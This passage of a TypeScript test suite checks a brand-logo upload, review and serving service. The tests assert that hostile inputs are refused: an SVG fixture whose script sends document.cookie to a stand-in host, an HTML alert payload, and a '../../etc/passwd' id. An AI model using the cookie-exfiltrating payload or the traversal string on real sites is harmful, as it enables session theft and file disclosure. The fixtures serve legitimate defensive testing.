import { test } from "node:test";
import assert from "node:assert/strict";
import { DatabaseSync, type SQLInputValue } from "node:sqlite";
import { readFileSync, readdirSync } from "node:fs";
import {
  APPROVABLE_PERMISSION_VERSIONS, BRAND_ASSET_PERMISSION_STATEMENT,
  BRAND_ASSET_PERMISSION_VERSION, BrandAssetReviewService, BrandAssetService,
} from "../lib/business/brand-assets.ts";
import {
  DatabaseBrandAssetStore, brandAssetStorageKey, type BrandAssetStore,
} from "../lib/business/brand-storage.ts";
import {
  MAX_BRAND_ASSET_BYTES, brandImageDigest, decodeBrandImage, inspectBrandImage,
} from "../lib/business/brand-image.ts";
import type { Database, Statement } from "../lib/preseason/repository.ts";

/**
 * The company logo: what may be stored, who may store it, who may decide on it,
 * and who may see it.
 *
 * The invariant these tests exist for is the master plan's: only an APPROVED
 * brand asset is public. Everything else here supports it - that an unapproved
 * asset is confidential to its own company and a reviewer, that a reviewer's
 * approval can only ever apply to the exact bytes they looked at, and that an
 * upload is decided on by reading the bytes rather than by believing the caller.
 */
function migratedDatabase() {
  const sql=new DatabaseSync(":memory:");sql.exec("PRAGMA foreign_keys=ON");
  for(const file of readdirSync("drizzle").filter(file=>file.endsWith(".sql")).sort())
    sql.exec(readFileSync(`drizzle/${file}`,"utf8"));
  return sql;
}

function adapter(sql:DatabaseSync):Database {
  function prepare(query:string,values:SQLInputValue[]=[]):Statement {
    return {
      bind(...args:unknown[]) { return prepare(query,args as SQLInputValue[]); },
      async first<T>() { return (sql.prepare(query).get(...values)??null) as T|null; },
      async all<T>() { return {results:sql.prepare(query).all(...values) as T[]}; },
    };
  }
  return {prepare,async batch<T>(statements:Statement[]) {
    sql.exec("BEGIN");
    try {const results=[];for(const s of statements)results.push(await s.all<T>());sql.exec("COMMIT");return results;}
    catch(error){sql.exec("ROLLBACK");throw error;}
  }};
}

/** Holds a service at its transaction boundary so another write can land first. */
function heldAtTransaction(db:Database) {
  let release=()=>{}; let arrived=()=>{};
  const gate=new Promise<void>(settle=>{release=settle;});
  const reached=new Promise<void>(settle=>{arrived=settle;});
  const held:Database={
    prepare:(query:string)=>db.prepare(query),
    async batch<T>(statements:Statement[]) { arrived();await gate;return db.batch<T>(statements); },
  };
  return {db:held,release,reached};
}

/*
 * Image fixtures.
 *
 * The inspector is a header parser - it never decodes pixel data - so these are
 * byte-accurate headers with filler payloads, which is exactly the surface under
 * test. The hostile ones are the shapes that matter: a document pretending to be
 * a picture, and a picture whose header lies.
 */
function png(width:number,height:number,padding=16):Uint8Array {
  const bytes=new Uint8Array(33+padding);
  bytes.set([0x89,0x50,0x4e,0x47,0x0d,0x0a,0x1a,0x0a],0);
  const view=new DataView(bytes.buffer);
  view.setUint32(8,13);
  bytes.set([0x49,0x48,0x44,0x52],12);
  view.setUint32(16,width);view.setUint32(20,height);
  bytes[24]=8;bytes[25]=6;
  bytes.fill(0x7a,33);
  return bytes;
}

function jpeg(width:number,height:number):Uint8Array {
  const head=[0xff,0xd8,0xff,0xe0,0x00,0x10,0x4a,0x46,0x49,0x46,0x00,0x01,0x01,0x00,
    0x00,0x01,0x00,0x01,0x00,0x00];
  const frame=[0xff,0xc0,0x00,0x11,0x08,(height>>8)&0xff,height&0xff,(width>>8)&0xff,width&0xff,
    0x03,0x01,0x11,0x00,0x02,0x11,0x01,0x03,0x11,0x01];
  return new Uint8Array([...head,...frame,0xff,0xd9]);
}

function webp(width:number,height:number):Uint8Array {
  const bytes=new Uint8Array(40);
  const view=new DataView(bytes.buffer);
  bytes.set([0x52,0x49,0x46,0x46],0);
  view.setUint32(4,bytes.length-8,true);
  bytes.set([0x57,0x45,0x42,0x50],8);
  bytes.set([0x56,0x50,0x38,0x4c],12);
  view.setUint32(16,bytes.length-20,true);
  bytes[20]=0x2f;
  view.setUint32(21,(width-1)|((height-1)<<14),true);
  return bytes;
}

const utf8=(text:string)=>new TextEncoder().encode(text);
const SVG=utf8(`<svg xmlns="http://www.w3.org/2000/svg" width="200" height="200">`+
  `<script>fetch("https://evil.test/"+document.cookie)</script></svg>`);
const HTML=utf8("<!DOCTYPE html><html><body><script>alert(1)</script></body></html>");

const base64=(bytes:Uint8Array)=>{
  let binary="";
  for(const byte of bytes)binary+=String.fromCharCode(byte);
  return btoa(binary);
};

const LOGO=png(256,256);
const OTHER_LOGO=png(128,128,64);
const NOW=1_700_000_000_000;
const NOTES="This logo is a photograph of a shopfront rather than the company mark.";

type Fixture={sql:DatabaseSync;db:Database;assets:BrandAssetService;review:BrandAssetReviewService};

/**
 * A company that exists, its owner, a second unrelated company with its own
 * owner, a reviewer, and a viewer-role member. Seeded directly: the journey that
 * produces these rows is covered by the submission and review suites, and what
 * is under test here is what happens once they exist.
 */
function setup():Fixture {
  const sql=migratedDatabase();
  const db=adapter(sql);
  const account=(id:string,email:string,workVerified=true)=>
    sql.prepare(`INSERT INTO accounts(id,provider,subject,email,email_verified_at,
      work_email_verified_at,created_at) VALUES (?,'password',?,?,?,?,1)`)
      .run(id,email,email,1,workVerified?1:null);
  const company=(id:string,domain:string)=>
    sql.prepare(`INSERT INTO companies(id,slug,name,legal_name,registration_number,domain,
      country,sector,created_at) VALUES (?,?,?,?,?,?,'CZ','Manufacturing',1)`)
      .run(id,id,id,`${id} s.r.o.`,`CZ-${id}`,domain);
  const member=(companyId:string,accountId:string,role:string)=>
    sql.prepare("INSERT INTO memberships(company_id,account_id,role,created_at) VALUES (?,?,?,1)")
      .run(companyId,accountId,role);
  const claim=(companyId:string,accountId:string,domain:string)=>
    sql.prepare(`INSERT INTO business_work_email_claims(company_id,account_id,domain,work_email,
      verified_at,created_at) VALUES (?,?,?,?,1,1)`).run(companyId,accountId,domain,`petr@${domain}`);

  account("owner","owner@personal.test");
  account("colleague","colleague@personal.test");
  account("rival","rival@personal.test");
  account("reviewer","reviewer@operator.test");
  account("stranger","stranger@personal.test");
  company("acme","acme.test");
  company("rival-co","rival.test");
  member("acme","owner","owner");
  member("acme","colleague","viewer");
  member("rival-co","rival","owner");
  claim("acme","owner","acme.test");
  claim("acme","colleague","acme.test");
  claim("rival-co","rival","rival.test");
  sql.prepare("INSERT INTO platform_roles(account_id,role,created_at) VALUES ('reviewer','reviewer',1)").run();

  return {sql,db,assets:new BrandAssetService(db,new DatabaseBrandAssetStore(db)),
    review:new BrandAssetReviewService(db)};
}

const upload=(bytes:Uint8Array)=>({data:base64(bytes),permissionAccepted:true,
  permissionVersion:BRAND_ASSET_PERMISSION_VERSION});

const count=(sql:DatabaseSync,query:string,...values:SQLInputValue[])=>
  (sql.prepare(query).get(...values) as {n:number}).n;

async function submitLogo(fixture:Fixture,bytes=LOGO,now=NOW) {
  const result=await fixture.assets.submit("owner","acme",upload(bytes),now);
  assert.equal(result.status,"submitted",
    result.status==="rejected"?`unexpected refusal: ${result.reason}`:"");
  if(result.status!=="submitted")throw new Error("unreachable");
  return result.asset;
}

// 1
test("the bytes decide what an image is, and a document is never an image",()=>{
  for(const [bytes,expected] of [
    [png(256,256),{mimeType:"image/png",width:256,height:256}],
    [jpeg(300,200),{mimeType:"image/jpeg",width:300,height:200}],
    [webp(512,256),{mimeType:"image/webp",width:512,height:256}],
  ] as const) {
    const result=inspectBrandImage(bytes);
    assert.equal(result.status,"ok");
    if(result.status!=="ok")throw new Error("unreachable");
    assert.equal(result.image.mimeType,expected.mimeType);
    assert.deepEqual([result.image.width,result.image.height],[expected.width,expected.height]);
  }

  // An SVG is an executable document, not a picture. It is refused for being an
  // unknown format rather than sanitised, and so is everything else.
  for(const hostile of [SVG,HTML,utf8("%PDF-1.7"),utf8("GIF89a"),utf8("    ftypisom")])
    assert.deepEqual(inspectBrandImage(hostile),{status:"rejected",reason:"unsupported_type"});

  // A PNG signature in front of something that is not a PNG gets no further
  // than the header the format promises.
  assert.deepEqual(inspectBrandImage(new Uint8Array([
    0x89,0x50,0x4e,0x47,0x0d,0x0a,0x1a,0x0a,...SVG])),{status:"rejected",reason:"malformed"});
  assert.deepEqual(inspectBrandImage(png(256,256).subarray(0,20)),
    {status:"rejected",reason:"malformed"});
  assert.deepEqual(inspectBrandImage(new Uint8Array([0xff,0xd8,0xff,0xe0,0xff,0xff])),
    {status:"rejected",reason:"malformed"});

  // Size, in both directions. The upper pixel bound is a decompression bomb
  // guard: a tiny file may declare an enormous canvas.
  assert.deepEqual(inspectBrandImage(new Uint8Array(0)),{status:"rejected",reason:"empty"});
  assert.deepEqual(inspectBrandImage(png(256,256,MAX_BRAND_ASSET_BYTES)),
    {status:"rejected",reason:"too_large"});
  assert.deepEqual(inspectBrandImage(png(16,16)),{status:"rejected",reason:"too_small"});
  assert.deepEqual(inspectBrandImage(png(40000,40000)),{status:"rejected",reason:"too_large_pixels"});
});

// 2
test("an oversized upload is refused from its encoding, before it is decoded",()=>{
  assert.deepEqual(decodeBrandImage("not base64!"),{status:"rejected",reason:"invalid_encoding"});
  assert.deepEqual(decodeBrandImage(""),{status:"rejected",reason:"empty"});
  assert.deepEqual(decodeBrandImage(42),{status:"rejected",reason:"empty"});
  // Four base64 characters are three bytes, so the decoded size is known from
  // the string length alone and the limit applies before any allocation.
  const oversized="A".repeat(4*Math.ceil((MAX_BRAND_ASSET_BYTES+1)/3));
  assert.deepEqual(decodeBrandImage(oversized),{status:"rejected",reason:"too_large"});
  const decoded=decodeBrandImage(base64(LOGO));
  assert.equal(decoded.status,"ok");
});

// 3
test("an owner submits a logo, and nothing about it is public yet",async()=>{
  const fixture=setup();
  try {
    const asset=await submitLogo(fixture);
    assert.equal(asset.state,"pending");
    assert.equal(asset.mimeType,"image/png");
    assert.deepEqual([asset.width,asset.height],[256,256]);
    assert.equal(asset.permissionVersion,BRAND_ASSET_PERMISSION_VERSION);
    assert.equal(asset.checksum,await brandImageDigest(LOGO));

    // The bytes went to the storage port under a key the server derived, never
    // one a caller could name.
    const row=fixture.sql.prepare("SELECT storage_key AS key,submitted_by AS by FROM brand_assets WHERE id=?")
      .get(asset.id) as {key:string;by:string};
    assert.equal(row.key,brandAssetStorageKey("acme",asset.id));
    assert.equal(row.by,"owner");
    assert.equal(count(fixture.sql,"SELECT COUNT(*) AS n FROM brand_asset_objects WHERE storage_key=?",
      row.key),1);

    // The audit says what was submitted, tied to the digest.
    const audit=fixture.sql.prepare(`SELECT actor_id AS actor,details_json AS details
      FROM audit_events WHERE action='business.brand_asset_submitted' AND target_id=?`)
      .get(asset.id) as {actor:string;details:string};
    assert.equal(audit.actor,"owner");
    assert.equal((JSON.parse(audit.details) as {checksum:string}).checksum,asset.checksum);

    // Nothing is approved, so nothing renders publicly.
    assert.deepEqual(await fixture.assets.content(asset.id,null),
      {status:"rejected",reason:"not_found"});
    const status=await fixture.assets.status("owner","acme");
    assert.equal(status.status,"ok");
    if(status.status!=="ok")throw new Error("unreachable");
    assert.equal(status.value.current?.id,asset.id);
    assert.equal(status.value.approved,null);
  } finally {fixture.sql.close();}
});

// 4
test("only the company's own writers may submit a logo for it",async()=>{
  const fixture=setup();
  try {
    // Another company's owner, naming somebody else's company id.
    assert.deepEqual(await fixture.assets.submit("rival","acme",upload(LOGO),NOW),
      {status:"rejected",reason:"forbidden"});
    // A member whose role is read-only.
    assert.deepEqual(await fixture.assets.submit("colleague","acme",upload(LOGO),NOW),
      {status:"rejected",reason:"forbidden"});
    // Somebody with no relationship to any company at all.
    assert.deepEqual(await fixture.assets.submit("stranger","acme",upload(LOGO),NOW),
      {status:"rejected",reason:"forbidden"});
    // An owner whose company-scoped claim is gone: membership alone is not
    // Business standing.
    fixture.sql.prepare("DELETE FROM business_work_email_claims WHERE account_id='owner'").run();
    assert.deepEqual(await fixture.assets.submit("owner","acme",upload(LOGO),NOW),
      {status:"rejected",reason:"forbidden"});

    // A refusal is total: no row, and not a single stored byte.
    assert.equal(count(fixture.sql,"SELECT COUNT(*) AS n FROM brand_assets"),0);
    assert.equal(count(fixture.sql,"SELECT COUNT(*) AS n FROM brand_asset_objects"),0);
    assert.equal(count(fixture.sql,"SELECT COUNT(*) AS n FROM audit_events"),0);
  } finally {fixture.sql.close();}
});

// 5
test("a disabled owner writes nothing, and the permission has to be the current one",async()=>{
  const fixture=setup();
  try {
    assert.deepEqual(await fixture.assets.submit("owner","acme",
      {...upload(LOGO),permissionAccepted:false},NOW),
      {status:"rejected",reason:"permission_required"});
    // A page open since before the wording changed cannot record consent to the
    // new version against the old text.
    assert.deepEqual(await fixture.assets.submit("owner","acme",
      {...upload(LOGO),permissionVersion:"business-brand-asset-permission-2019-01"},NOW),
      {status:"rejected",reason:"permission_version_stale"});

    fixture.sql.prepare("UPDATE accounts SET disabled_at=5,lifecycle_state='suspended' WHERE id='owner'").run();
    assert.deepEqual(await fixture.assets.submit("owner","acme",upload(LOGO),NOW),
      {status:"rejected",reason:"forbidden"});
    assert.equal(count(fixture.sql,"SELECT COUNT(*) AS n FROM brand_assets"),0);
    assert.equal(count(fixture.sql,"SELECT COUNT(*) AS n FROM brand_asset_objects"),0);
  } finally {fixture.sql.close();}
});

// 6
test("an owner disabled while the upload is in flight writes nothing, bytes included",async()=>{
  const fixture=setup();
  try {
    const held=heldAtTransaction(fixture.db);
    const service=new BrandAssetService(held.db,new DatabaseBrandAssetStore(held.db));
    const inFlight=service.submit("owner","acme",upload(LOGO),NOW);
    await held.reached;
    // Authorized when the request was checked, not when it commits: exactly the
    // gap `COMPANY_MAY_WRITE_BRAND` travels into the statement to close.
    fixture.sql.prepare("UPDATE memberships SET role='viewer' WHERE account_id='owner'").run();
    held.release();
    const result=await inFlight;
    assert.deepEqual(result,{status:"rejected",reason:"forbidden"});
    assert.equal(count(fixture.sql,"SELECT COUNT(*) AS n FROM brand_assets"),0);
    assert.equal(count(fixture.sql,"SELECT COUNT(*) AS n FROM audit_events"),0);
    // "Writes nothing" has to include the picture. An upload refused at the
    // transaction boundary that had already stored its bytes would leave an
    // image nobody approved sitting in the object store, referenced by no row
    // and explained by nothing.
    assert.equal(count(fixture.sql,"SELECT COUNT(*) AS n FROM brand_asset_objects"),0);
  } finally {fixture.sql.close();}
});

// 6b
test("an upload whose bytes cannot be stored leaves neither bytes nor a row",async()=>{
  const fixture=setup();
  try {
    // A store that fails at exactly the moment the transaction runs it: the
    // other order - bytes first, row second - cannot produce this case at all,
    // which is the point.
    const refuses:Statement={
      bind:()=>refuses,
      async first<T>():Promise<T|null> { throw new Error("object store refused the write"); },
      async all<T>():Promise<{results:T[]}> { throw new Error("object store refused the write"); },
    };
    const failing:BrandAssetStore={
      putStatement:()=>refuses,
      get:key=>new DatabaseBrandAssetStore(fixture.db).get(key),
    };
    const service=new BrandAssetService(fixture.db,failing);
    assert.deepEqual(await service.submit("owner","acme",upload(LOGO),NOW),
      {status:"rejected",reason:"storage_unavailable"});
    assert.equal(count(fixture.sql,"SELECT COUNT(*) AS n FROM brand_assets"),0);
    assert.equal(count(fixture.sql,"SELECT COUNT(*) AS n FROM brand_asset_objects"),0);
    assert.equal(count(fixture.sql,"SELECT COUNT(*) AS n FROM audit_events"),0);

    // ...and the company can simply try again against a store that works.
    const asset=await submitLogo(fixture);
    assert.equal(asset.state,"pending");
    assert.equal(count(fixture.sql,"SELECT COUNT(*) AS n FROM brand_asset_objects"),1);
  } finally {fixture.sql.close();}
});

// 7
test("a replacement supersedes the pending logo and leaves the published one up",async()=>{
  const fixture=setup();
  try {
    const first=await submitLogo(fixture);
    const decision=await fixture.review.decide("reviewer",{assetId:first.id,checksum:first.checksum,
      expectedRevision:first.revision,decision:"approve",notes:"Matches the company mark."},NOW+1);
    assert.equal(decision.status,"approved");

    const second=await submitLogo(fixture,OTHER_LOGO,NOW+2);
    assert.equal(second.state,"pending");
    // The approved logo is still the published one while its replacement waits.
    const status=await fixture.assets.status("owner","acme");
    if(status.status!=="ok")throw new Error("unreachable");
    assert.equal(status.value.current?.id,second.id);
    assert.equal(status.value.approved?.id,first.id);
    assert.equal((await fixture.assets.content(first.id,null)).status,"ok");
    assert.equal((await fixture.assets.content(second.id,null)).status,"rejected");

    // A third submission supersedes the second, so only one logo is ever
    // waiting for an answer.
    const third=await submitLogo(fixture,png(300,300),NOW+3);
    assert.equal((fixture.sql.prepare("SELECT state FROM brand_assets WHERE id=?")
      .get(second.id) as {state:string}).state,"superseded");
    assert.equal(count(fixture.sql,
      "SELECT COUNT(*) AS n FROM brand_assets WHERE company_id='acme' AND state='pending'"),1);
    assert.equal(count(fixture.sql,`SELECT COUNT(*) AS n FROM audit_events
      WHERE action='business.brand_asset_superseded' AND target_id=?`,second.id),1);
    assert.equal(third.state,"pending");

    // ...and approving the replacement stands the previous one down in the same
    // transaction, so there is never a moment with two published logos.
    const promoted=await fixture.review.decide("reviewer",{assetId:third.id,checksum:third.checksum,
      expectedRevision:third.revision,decision:"approve",notes:"Approved."},NOW+4);
    assert.equal(promoted.status,"approved");
    assert.equal(count(fixture.sql,
      "SELECT COUNT(*) AS n FROM brand_assets WHERE company_id='acme' AND state='approved'"),1);
    assert.equal((await fixture.assets.content(first.id,null)).status,"rejected");
    assert.equal((await fixture.assets.content(third.id,null)).status,"ok");
  } finally {fixture.sql.close();}
});

// 8
test("only an independently authorized reviewer decides, and never on their own company",async()=>{
  const fixture=setup();
  try {
    const asset=await submitLogo(fixture);
    const decision={assetId:asset.id,checksum:asset.checksum,expectedRevision:asset.revision,
      decision:"approve" as const,notes:"Looks right."};

    // The company's own owner is not a reviewer, whatever they send.
    assert.deepEqual(await fixture.review.decide("owner",decision,NOW+1),
      {status:"rejected",reason:"forbidden"});
    assert.deepEqual(await fixture.review.decide("stranger",decision,NOW+1),
      {status:"rejected",reason:"forbidden"});

    // A reviewer who belongs to the company cannot decide on it, and it is not
    // offered to them either.
    fixture.sql.prepare(`INSERT INTO memberships(company_id,account_id,role,created_at)
      VALUES ('acme','reviewer','viewer',1)`).run();
    assert.deepEqual(await fixture.review.decide("reviewer",decision,NOW+1),
      {status:"rejected",reason:"own_company"});
    assert.deepEqual(await fixture.review.queue("reviewer"),[]);
    assert.equal((fixture.sql.prepare("SELECT state FROM brand_assets WHERE id=?")
      .get(asset.id) as {state:string}).state,"pending");

    fixture.sql.prepare("DELETE FROM memberships WHERE account_id='reviewer'").run();
    const queue=await fixture.review.queue("reviewer");
    assert.equal(queue.length,1);
    assert.equal(queue[0].id,asset.id);
    assert.equal(queue[0].companyName,"acme");
  } finally {fixture.sql.close();}
});

// 9
test("an approval applies only to the exact bytes the reviewer looked at",async()=>{
  const fixture=setup();
  try {
    const seen=await submitLogo(fixture);
    // The reviewer reads the queue... and the company replaces the logo before
    // the decision is sent.
    const replacement=await submitLogo(fixture,OTHER_LOGO,NOW+1);
    assert.notEqual(replacement.checksum,seen.checksum);

    assert.deepEqual(await fixture.review.decide("reviewer",{assetId:seen.id,checksum:seen.checksum,
      expectedRevision:seen.revision,decision:"approve",notes:"Approved."},NOW+2),
      {status:"rejected",reason:"not_reviewable"});
    // ...and naming the new asset with the digest of the old one is refused as
    // what it is: a decision about bytes that are no longer there.
    assert.deepEqual(await fixture.review.decide("reviewer",{assetId:replacement.id,
      checksum:seen.checksum,expectedRevision:replacement.revision,
      decision:"approve",notes:"Approved."},NOW+2),
      {status:"rejected",reason:"asset_replaced"});
    assert.equal(count(fixture.sql,
      "SELECT COUNT(*) AS n FROM brand_assets WHERE state='approved'"),0);
    assert.equal(count(fixture.sql,
      "SELECT COUNT(*) AS n FROM audit_events WHERE action='business.brand_asset_approved'"),0);

    // A stale revision is refused even when the digest still matches.
    assert.deepEqual(await fixture.review.decide("reviewer",{assetId:replacement.id,
      checksum:replacement.checksum,expectedRevision:replacement.revision+5,
      decision:"approve",notes:"Approved."},NOW+2),
      {status:"rejected",reason:"revision_conflict"});
  } finally {fixture.sql.close();}
});

// 10
test("a logo replaced while the approval is in flight is not approved by it",async()=>{
  const fixture=setup();
  try {
    const seen=await submitLogo(fixture);
    const held=heldAtTransaction(fixture.db);
    const inFlight=new BrandAssetReviewService(held.db).decide("reviewer",
      {assetId:seen.id,checksum:seen.checksum,expectedRevision:seen.revision,
        decision:"approve",notes:"Approved."},NOW+2);
    await held.reached;
    // Everything the decision was checked against was true when it was checked.
    const replacement=await submitLogo(fixture,OTHER_LOGO,NOW+1);
    held.release();

    assert.deepEqual(await inFlight,{status:"rejected",reason:"not_reviewable"});
    assert.equal(count(fixture.sql,"SELECT COUNT(*) AS n FROM brand_assets WHERE state='approved'"),0);
    assert.equal((fixture.sql.prepare("SELECT state FROM brand_assets WHERE id=?")
      .get(replacement.id) as {state:string}).state,"pending");
    assert.equal(count(fixture.sql,
      "SELECT COUNT(*) AS n FROM audit_events WHERE action LIKE 'business.brand_asset_%ed'"
      +" AND action<>'business.brand_asset_submitted' AND action<>'business.brand_asset_superseded'"),0);
  } finally {fixture.sql.close();}
});

// 11
test("a reviewer who loses the role while deciding writes nothing",async()=>{
  const fixture=setup();
  try {
    const asset=await submitLogo(fixture);
    for(const revoke of [
      ()=>fixture.sql.prepare("DELETE FROM platform_roles WHERE account_id='reviewer'").run(),
      ()=>fixture.sql.prepare("UPDATE accounts SET disabled_at=9,lifecycle_state='suspended' WHERE id='reviewer'").run(),
      ()=>fixture.sql.prepare(`INSERT INTO memberships(company_id,account_id,role,created_at)
        VALUES ('acme','reviewer','viewer',1)`).run(),
    ]) {
      const held=heldAtTransaction(fixture.db);
      const inFlight=new BrandAssetReviewService(held.db).decide("reviewer",
        {assetId:asset.id,checksum:asset.checksum,expectedRevision:asset.revision,
          decision:"approve",notes:"Approved."},NOW+2);
      await held.reached;
      revoke();
      held.release();
      const result=await inFlight;
      assert.equal(result.status,"rejected");
      if(result.status!=="rejected")throw new Error("unreachable");
      // The refusal names the security reason rather than telling somebody to
      // reload.
      assert.ok(["forbidden","own_company"].includes(result.reason),result.reason);
      assert.equal((fixture.sql.prepare("SELECT state FROM brand_assets WHERE id=?")
        .get(asset.id) as {state:string}).state,"pending");
      assert.equal(count(fixture.sql,
        "SELECT COUNT(*) AS n FROM audit_events WHERE action='business.brand_asset_approved'"),0);
      // Put the reviewer back for the next revocation.
      fixture.sql.prepare("DELETE FROM memberships WHERE account_id='reviewer'").run();
      fixture.sql.prepare("UPDATE accounts SET disabled_at=NULL,lifecycle_state='active' WHERE id='reviewer'").run();
      fixture.sql.prepare(`INSERT OR IGNORE INTO platform_roles(account_id,role,created_at)
        VALUES ('reviewer','reviewer',1)`).run();
    }
  } finally {fixture.sql.close();}
});

// 12
test("a refusal carries a reason the company can act on, and reopens the upload",async()=>{
  const fixture=setup();
  try {
    const asset=await submitLogo(fixture);
    const pinned={assetId:asset.id,checksum:asset.checksum,expectedRevision:asset.revision};
    assert.deepEqual(await fixture.review.decide("reviewer",
      {...pinned,decision:"reject",notes:"too small"},NOW+1),
      {status:"rejected",reason:"notes_required"});

    const refused=await fixture.review.decide("reviewer",
      {...pinned,decision:"reject",notes:NOTES},NOW+1);
    assert.equal(refused.status,"rejected_asset");
    if(refused.status!=="rejected_asset")throw new Error("unreachable");
    assert.equal(refused.asset.state,"rejected");
    assert.equal(refused.asset.reviewNotes,NOTES);
    assert.equal(refused.asset.approvedAt,null);

    // The company reads exactly those words, and nothing of it is public.
    const status=await fixture.assets.status("owner","acme");
    if(status.status!=="ok")throw new Error("unreachable");
    assert.equal(status.value.current?.reviewNotes,NOTES);
    assert.equal(status.value.approved,null);
    assert.deepEqual(await fixture.assets.content(asset.id,null),
      {status:"rejected",reason:"not_found"});

    // A rejected asset is finished: it cannot be decided on again.
    assert.deepEqual(await fixture.review.decide("reviewer",
      {...pinned,decision:"approve",notes:"Changed my mind."},NOW+2),
      {status:"rejected",reason:"not_reviewable"});

    // The company answers by uploading a replacement, which starts a new round.
    const replacement=await submitLogo(fixture,OTHER_LOGO,NOW+3);
    assert.equal(replacement.state,"pending");
  } finally {fixture.sql.close();}
});

// 13
test("an approved logo is public and an unapproved one is confidential",async()=>{
  const fixture=setup();
  try {
    const asset=await submitLogo(fixture);
    // Pending: its own company and a reviewer, and nobody else. A caller who may
    // not have it is told it does not exist rather than that it exists.
    for(const viewer of [null,"stranger","rival"])
      assert.deepEqual(await fixture.assets.content(asset.id,viewer),
        {status:"rejected",reason:"not_found"});
    for(const viewer of ["owner","colleague","reviewer"])
      assert.equal((await fixture.assets.content(asset.id,viewer)).status,"ok",
        `${viewer} must be able to see their own company's pending logo`);

    const approved=await fixture.review.decide("reviewer",{assetId:asset.id,checksum:asset.checksum,
      expectedRevision:asset.revision,decision:"approve",notes:"Approved."},NOW+1);
    assert.equal(approved.status,"approved");

    const served=await fixture.assets.content(asset.id,null);
    assert.equal(served.status,"ok");
    if(served.status!=="ok")throw new Error("unreachable");
    assert.equal(served.content.publiclyVisible,true);
    assert.equal(served.content.mimeType,"image/png");
    assert.deepEqual([...served.content.bytes],[...LOGO]);
    assert.equal(served.content.checksum,await brandImageDigest(LOGO));

    // The approval is recorded as an approval: who, when, and against which
    // bytes, with `approved_by` and the decision describing the same act.
    const row=fixture.sql.prepare(`SELECT approved_by AS approvedBy,approved_at AS approvedAt,
      reviewed_by AS reviewedBy,reviewed_at AS reviewedAt,permission_version AS permission
      FROM brand_assets WHERE id=?`).get(asset.id) as
      {approvedBy:string;approvedAt:number;reviewedBy:string;reviewedAt:number;permission:string};
    assert.deepEqual([row.approvedBy,row.reviewedBy],["reviewer","reviewer"]);
    assert.deepEqual([row.approvedAt,row.reviewedAt],[NOW+1,NOW+1]);
    assert.equal(row.permission,BRAND_ASSET_PERMISSION_VERSION);
    const audit=fixture.sql.prepare(`SELECT actor_id AS actor,details_json AS details
      FROM audit_events WHERE action='business.brand_asset_approved' AND target_id=?`)
      .get(asset.id) as {actor:string;details:string};
    assert.equal(audit.actor,"reviewer");
    assert.equal((JSON.parse(audit.details) as {checksum:string}).checksum,asset.checksum);
  } finally {fixture.sql.close();}
});

// 14
test("served bytes are the bytes that were approved, or nothing is served",async()=>{
  const fixture=setup();
  try {
    const asset=await submitLogo(fixture);
    await fixture.review.decide("reviewer",{assetId:asset.id,checksum:asset.checksum,
      expectedRevision:asset.revision,decision:"approve",notes:"Approved."},NOW+1);
    assert.equal((await fixture.assets.content(asset.id,null)).status,"ok");

    // Bytes swapped underneath an approved row - the shape a compromised or
    // buggy store would produce - are refused rather than served as approved.
    fixture.sql.prepare("UPDATE brand_asset_objects SET checksum=? WHERE storage_key=?")
      .run("0".repeat(64),brandAssetStorageKey("acme",asset.id));
    assert.deepEqual(await fixture.assets.content(asset.id,null),
      {status:"rejected",reason:"unavailable"});

    // A missing object is not a broken image either.
    fixture.sql.prepare("DELETE FROM brand_asset_objects").run();
    assert.deepEqual(await fixture.assets.content(asset.id,null),
      {status:"rejected",reason:"unavailable"});
    // An id nobody minted is simply not found.
    assert.deepEqual(await fixture.assets.content("../../etc/passwd","owner"),
      {status:"rejected",reason:"not_found"});
    assert.deepEqual(await fixture.assets.content(null,"owner"),
      {status:"rejected",reason:"not_found"});
  } finally {fixture.sql.close();}
});

// 14b
test("bytes swapped for bytes of the same size, under untouched metadata, are not served",async()=>{
  const fixture=setup();
  try {
    const asset=await submitLogo(fixture);
    await fixture.review.decide("reviewer",{assetId:asset.id,checksum:asset.checksum,
      expectedRevision:asset.revision,decision:"approve",notes:"Approved."},NOW+1);
    assert.equal((await fixture.assets.content(asset.id,null)).status,"ok");

    // The one substitution every metadata comparison in the world misses: a
    // different picture, the same length, and every recorded fact about it -
    // digest, type, size, on the object AND on the asset row - left exactly as
    // the reviewer saw it. Only re-hashing what actually came back catches this,
    // and catching it is the difference between serving the logo that was
    // approved and serving whatever is in that row now.
    const swapped=png(256,256);
    swapped.fill(0x41,33);
    assert.equal(swapped.length,LOGO.length);
    assert.notDeepEqual([...swapped],[...LOGO]);
    fixture.sql.prepare("UPDATE brand_asset_objects SET bytes=? WHERE storage_key=?")
      .run(swapped,brandAssetStorageKey("acme",asset.id));
    // Nothing else moved: the object row still claims the approved digest, the
    // approved type and the approved size.
    const stored=fixture.sql.prepare(`SELECT checksum,byte_size AS byteSize,content_type AS contentType
      FROM brand_asset_objects WHERE storage_key=?`).get(brandAssetStorageKey("acme",asset.id)) as
      {checksum:string;byteSize:number;contentType:string};
    assert.deepEqual([stored.checksum,stored.byteSize,stored.contentType],
      [asset.checksum,asset.byteSize,"image/png"]);

    assert.deepEqual(await fixture.assets.content(asset.id,null),
      {status:"rejected",reason:"unavailable"});
    // Confidential readers get nothing either: it is the bytes that are wrong,
    // not the reader.
    for(const viewer of ["owner","reviewer"])
      assert.deepEqual(await fixture.assets.content(asset.id,viewer),
        {status:"rejected",reason:"unavailable"});

    // Putting the approved bytes back makes it servable again, which shows the
    // refusal was about the substitution rather than about the row.
    fixture.sql.prepare("UPDATE brand_asset_objects SET bytes=? WHERE storage_key=?")
      .run(LOGO,brandAssetStorageKey("acme",asset.id));
    assert.equal((await fixture.assets.content(asset.id,null)).status,"ok");
  } finally {fixture.sql.close();}
});

// 14c
test("an asset recorded under no confirmation this product stands behind cannot be approved",async()=>{
  const fixture=setup();
  try {
    const asset=await submitLogo(fixture);
    // The founder/legal answer arrives and retires this wording, or a row
    // arrives carrying wording that was never ours. Either way the version the
    // asset records is no longer one an approval may rest on.
    fixture.sql.prepare("UPDATE brand_assets SET permission_version='withdrawn-wording' WHERE id=?")
      .run(asset.id);
    const pinned={assetId:asset.id,checksum:asset.checksum,expectedRevision:asset.revision};
    assert.deepEqual(await fixture.review.decide("reviewer",
      {...pinned,decision:"approve",notes:"Looks right."},NOW+1),
      {status:"rejected",reason:"permission_unavailable"});
    // Nothing was published, and the refusal says what it is rather than
    // inventing an acceptance to publish on.
    assert.equal(count(fixture.sql,"SELECT COUNT(*) AS n FROM brand_assets WHERE state='approved'"),0);
    assert.equal(count(fixture.sql,
